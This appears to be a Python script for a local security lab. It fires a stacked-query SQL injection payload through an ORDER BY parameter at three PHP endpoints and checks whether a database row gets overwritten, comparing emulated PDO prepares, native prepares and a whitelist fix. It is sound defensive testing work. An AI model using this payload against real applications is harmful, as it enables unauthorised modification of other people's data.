#!/usr/bin/env python3
"""
PDO 预处理失效靶场：三格单变量对照。

判据只看数据库副产物（id=2 的 name），不看页面文字、不看 HTTP 状态码。
每格开打前都先调 reset.php 清零，并回读确认，防止上一轮残留造成假阳性。

三格：
  L1  emulate=true  + 标识符拼接 + 多语句  -> 预期 pwned
  L2  emulate=false + 代码与 L1 逐字相同    -> 预期 bob
  L3  emulate=true  + 标识符白名单          -> 预期 bob

纯标准库，urllib 走 HTTP，不碰数据库端口（宿主机也够不到）。
"""

import argparse
import html
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:19100"
PAYLOAD = "name; UPDATE users SET name='pwned' WHERE id=2-- "

CASES = [
    ("L1", "emulate=true,  标识符拼接", "pwned"),
    ("L2", "emulate=false, 代码同 L1", "bob"),
    ("L3", "emulate=true,  白名单修复", "bob"),
]


def http_get(path, params=None):
    """发一个 GET，返回 (HTTP 状态码, 响应文本)。超时给 8 秒。"""
    url = BASE + path
    if params:
        url += "?" + urllib.parse.urlencode(params)
    with urllib.request.urlopen(url, timeout=8) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")


def snapshot():
    """读数据库当前状态，只取 id2_name 这个判据位。"""
    _code, body = http_get("/snapshot.php")
    return json_loads(body)["id2_name"]


def json_loads(body):
    """用标准库 json，单独包一层方便出错时看清原文。"""
    import json
    try:
        return json.loads(body)
    except ValueError:
        raise RuntimeError("snapshot.php 返回的不是 JSON: " + body[:200])


def reset():
    """清零并回读，确认真的回到 bob 才继续。"""
    _code, body = http_get("/reset.php")
    state = json_loads(body)
    if not state.get("ok") or state.get("id2_name") != "bob":
        raise RuntimeError("清零失败: " + body[:200])
    return snapshot()


def extract_error(body):
    """从页面里抠出 PDO 异常原文；页面会把 HTML 转义，这里还原。"""
    m = re.search(r'<pre class="err">(.*?)</pre>', body, re.S)
    if not m:
        return "(无异常)"
    return html.unescape(m.group(1)).strip()


def fire(level):
    """打一关，返回 (HTTP 状态码, 异常原文)。"""
    code, body = http_get("/" + level.lower() + ".php", {"order": PAYLOAD})
    return code, extract_error(body)


def run_case(level, desc, expected):
    before = reset()
    if before != "bob":
        raise RuntimeError("清零后仍是 " + repr(before))

    code, err = fire(level)
    after = snapshot()
    ok = (after == expected)
    print("[%s] %-24s HTTP %d" % (level, desc, code))
    print("     异常: %s" % err.splitlines()[0][:120])
    print("     副产物: id2_name=%s  期望=%s  %s" % (after, expected, "OK" if ok else "FAIL"))
    return ok


def main():
    global BASE
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--base", default=BASE, help="靶场地址，默认 " + BASE)
    args = ap.parse_args()

    BASE = args.base.rstrip("/")

    print("payload: %s\n" % PAYLOAD)
    results = []
    for level, desc, expected in CASES:
        results.append(run_case(level, desc, expected))
        print()

    # 收尾清零：不把 pwned 留在靶场里，方便下一次手工重打
    final = reset()
    print("收尾清零: id2_name=%s" % final)
    passed = sum(results)
    print("\n%d/%d 通过" % (passed, len(results)))
    if passed != len(results):
        sys.exit(1)
    print("单变量对照成立：只有 L1 产生了数据库副产物。")


if __name__ == "__main__":
    main()
